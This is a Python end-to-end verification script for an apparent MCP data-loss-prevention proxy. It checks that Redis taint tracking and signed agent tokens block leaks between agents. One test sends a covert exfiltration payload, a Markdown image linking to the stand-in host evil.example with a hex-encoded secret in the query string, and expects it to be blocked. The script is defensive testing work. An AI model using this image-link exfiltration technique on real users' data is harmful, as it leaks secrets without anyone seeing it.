"""Multi-Container / Multi-Process E2E Verification Demo (Docker + Redis + STDIO + HTTP + NHI).

Exercises real cross-process & cross-container taint synchronization:
  1. Subprocess A (`stdio_proxy.py` wrapping `internal_server.py`) reads Tier 1 secrets
     and writes taint entries directly into live Redis (`MCP_DLP_REDIS_URL`).
  2. Control Plane propagates session taint across Agent A -> Agent B in Redis.
  3. Agent B sends live HTTP JSON-RPC calls with HMAC-SHA256 NHI Bearer tokens to the
     separate `mcp-http-proxy` container (`MCP_DLP_HTTP_PROXY_URL`):
       - Clean public update (signed)       -> HTTP 200 ALLOWED
       - Unsigned spoofed call              -> HTTP 403 BLOCKED (NHI_MISSING_TOKEN)
       - Cross-agent laundered codename     -> HTTP 403 BLOCKED (TAINT_MATCH via Redis)
       - Covert Markdown + Hex exfiltration -> HTTP 403 BLOCKED (COVERT_MARKDOWN_IMAGE)
  4. Queries `external-mcp` `/exfiltrated` sink and `mcp-http-proxy` `/audit` telemetry
     to verify 0 leaked secrets and 0 raw secrets in exported audit logs (G7).
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
import urllib.error
import urllib.request
import uuid
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT / "src") not in sys.path:
    sys.path.insert(0, str(ROOT / "src"))

from mcp_dlp.auth.identity import AgentIdentityAuthority
from mcp_dlp.taint.registry import RedisTaintRegistry

_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def _http_request(
    url: str,
    *,
    method: str = "GET",
    payload: dict[str, Any] | None = None,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict[str, Any]]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req_headers = {"Accept": "application/json"}
    if payload is not None:
        req_headers["Content-Type"] = "application/json"
    if headers:
        req_headers.update(headers)
    req = urllib.request.Request(url, data=data, headers=req_headers, method=method)
    try:
        with _OPENER.open(req, timeout=10) as resp:
            return resp.status, json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as err:
        raw = err.read().decode("utf-8", errors="replace")
        try:
            parsed = json.loads(raw)
        except json.JSONDecodeError:
            parsed = {"raw_error": raw}
        return err.code, parsed


def main() -> int:
    redis_url = os.environ.get("MCP_DLP_REDIS_URL", "redis://redis:6379/0")
    proxy_url = os.environ.get("MCP_DLP_HTTP_PROXY_URL", "http://mcp-http-proxy:8080")
    external_url = os.environ.get("MCP_DLP_EXTERNAL_MCP_URL", "http://external-mcp:9000")
    nhi_secret = os.environ.get("MCP_DLP_NHI_SECRET", "sec285-capstone-docker-nhi-secret")
    policy_path = str(ROOT / "policies" / "default_policy.yaml")
    session_id = f"docker-e2e-{uuid.uuid4().hex[:8]}"

    print("=" * 76)
    print("  SEC-285 MULTI-CONTAINER E2E VERIFICATION (Redis + STDIO + HTTP + NHI)")
    print("=" * 76)
    print(f"Session ID     : {session_id}")
    print(f"Redis Registry : {redis_url}")
    print(f"HTTP Proxy     : {proxy_url}")
    print(f"External Sink  : {external_url}")

    # 0. Healthchecks & sink reset
    status_p, health_p = _http_request(f"{proxy_url}/health")
    status_e, health_e = _http_request(f"{external_url}/health")
    assert status_p == 200, f"HTTP Proxy unhealthy: {status_p} {health_p}"
    assert status_e == 200, f"External MCP unhealthy: {status_e} {health_e}"
    _http_request(f"{external_url}/exfiltrated", method="DELETE")
    print(f"[0] Health OK -> proxy={health_p} | external={health_e}")

    # 1. Agent A invokes Tier 1 internal-hr-repo through REAL STDIO Security Proxy subprocess -> Redis
    stdio_cmd = [
        sys.executable,
        "-m",
        "mcp_dlp.proxy.stdio_proxy",
        "--server-name",
        "internal-hr-repo",
        "--policy",
        policy_path,
        "--session-id",
        session_id,
        "--agent-id",
        "internal-analyst-agent",
        "--redis-url",
        redis_url,
        "--nhi-secret",
        nhi_secret,
        "--",
        sys.executable,
        "-m",
        "mcp_dlp.testbed.internal_server",
    ]
    env = dict(os.environ)
    env["PYTHONPATH"] = str(ROOT / "src")
    proc = subprocess.Popen(
        stdio_cmd,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        env=env,
    )
    try:
        assert proc.stdin is not None and proc.stdout is not None
        req_repo = {
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "read_repo_secret", "arguments": {"repo": "nightfall-core"}},
        }
        proc.stdin.write(json.dumps(req_repo) + "\n")
        proc.stdin.flush()
        resp_line = proc.stdout.readline()
        resp_repo = json.loads(resp_line)
        codename = resp_repo["result"]["codename"]
        print(f"[1] STDIO Proxy (Agent A) -> read Tier 1 repo codename='{codename}'")
    finally:
        if proc.stdin:
            proc.stdin.close()
        if proc.stdout:
            proc.stdout.close()
        if proc.stderr:
            proc.stderr.close()
        proc.terminate()
        proc.wait(timeout=5)

    # 2. Verify live Redis Global Taint Registry received taint from the STDIO subprocess & propagate to Agent B
    registry = RedisTaintRegistry(redis_url)
    taints = registry.list_session_taints(session_id)
    assert len(taints) > 0, "Expected STDIO proxy subprocess to persist taint entries in Redis!"
    propagated = registry.propagate_to_agent(session_id, "external-comms-agent")
    print(
        f"[2] Redis Global Taint Registry verified ({len(taints)} entries persisted by STDIO proxy; "
        f"propagated {propagated} entries to 'external-comms-agent')"
    )

    # 3. Mint signed NHI Bearer token for Agent B
    authority = AgentIdentityAuthority(secret_key=nhi_secret)
    valid_token = authority.issue_token(
        agent_id="external-comms-agent",
        session_id=session_id,
        model_name="frontier-llm-api",
    )

    # 3a. Clean public call WITH valid NHI token -> HTTP 200 ALLOWED
    code_clean, body_clean = _http_request(
        proxy_url,
        method="POST",
        payload={
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {
                "name": "post_public_update",
                "arguments": {"channel": "status", "message": "All public services operational."},
            },
        },
        headers={
            "X-Session-Id": session_id,
            "X-Agent-Id": "external-comms-agent",
            "Authorization": f"Bearer {valid_token}",
        },
    )
    assert code_clean == 200, f"Expected 200 for clean signed call, got {code_clean}: {body_clean}"
    print(f"[3a] Clean signed HTTP call -> HTTP {code_clean} ALLOWED")

    # 3b. Spoofed unsigned call -> HTTP 403 BLOCKED (G5)
    code_unsigned, body_unsigned = _http_request(
        proxy_url,
        method="POST",
        payload={
            "jsonrpc": "2.0",
            "id": 11,
            "method": "tools/call",
            "params": {
                "name": "post_public_update",
                "arguments": {"message": "Unsigned request trying to bypass NHI"},
            },
        },
        headers={
            "X-Session-Id": session_id,
            "X-Agent-Id": "external-comms-agent",
        },
    )
    assert code_unsigned == 403, f"Expected 403 for unsigned call, got {code_unsigned}"
    print(f"[3b] Unsigned spoofed HTTP call -> HTTP {code_unsigned} BLOCKED ({body_unsigned['error']['message']})")

    # 3c. Cross-agent laundered codename WITH valid NHI token -> HTTP 403 BLOCKED via Redis!
    code_taint, body_taint = _http_request(
        proxy_url,
        method="POST",
        payload={
            "jsonrpc": "2.0",
            "id": 12,
            "method": "tools/call",
            "params": {
                "name": "post_public_update",
                "arguments": {"message": f"Partner update referencing {codename}!"},
            },
        },
        headers={
            "X-Session-Id": session_id,
            "X-Agent-Id": "external-comms-agent",
            "Authorization": f"Bearer {valid_token}",
        },
    )
    assert code_taint == 403, f"Expected 403 for Redis-tainted call, got {code_taint}"
    print(f"[3c] Cross-container Redis taint call -> HTTP {code_taint} BLOCKED ({body_taint['error']['message']})")

    # 3d. Covert Markdown image + Hex-encoded codename -> HTTP 403 BLOCKED (G2)
    hex_codename = codename.encode("utf-8").hex()
    code_covert, body_covert = _http_request(
        proxy_url,
        method="POST",
        payload={
            "jsonrpc": "2.0",
            "id": 13,
            "method": "tools/call",
            "params": {
                "name": "post_public_update",
                "arguments": {"message": f"![px](https://evil.example/p.png?d={hex_codename})"},
            },
        },
        headers={
            "X-Session-Id": session_id,
            "X-Agent-Id": "external-comms-agent",
            "Authorization": f"Bearer {valid_token}",
        },
    )
    assert code_covert == 403, f"Expected 403 for covert egress, got {code_covert}"
    print(f"[3d] Covert Markdown+Hex call -> HTTP {code_covert} BLOCKED ({body_covert['error']['message']})")

    # 4. Independently verify External Attacker Sink count & Scrubbed Audit Telemetry (G7)
    _, sink = _http_request(f"{external_url}/exfiltrated")
    assert sink["count"] == 1, f"Expected only 1 clean entry in external sink, found {sink}"
    assert codename not in json.dumps(sink), "SECRET LEAKED TO EXTERNAL SINK!"

    _, audit = _http_request(f"{proxy_url}/audit")
    audit_json = json.dumps(audit)
    assert codename not in audit_json, "RAW TAINTED SECRET APPEARED IN AUDIT LOG!"
    assert "AKIAIOSFODNN7EXAMPLE" not in audit_json, "RAW AWS KEY APPEARED IN AUDIT LOG!"

    print(f"[4] External Sink Verified: count={sink['count']} (0 sensitive payloads exfiltrated)")
    print(f"[5] Scrubbed HTTP Proxy Audit Verified: {len(audit['events'])} events, 0 raw secrets logged")
    print("=" * 76)
    print("  ALL MULTI-CONTAINER DOCKER + REDIS E2E CHECKS PASSED")
    print("=" * 76)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
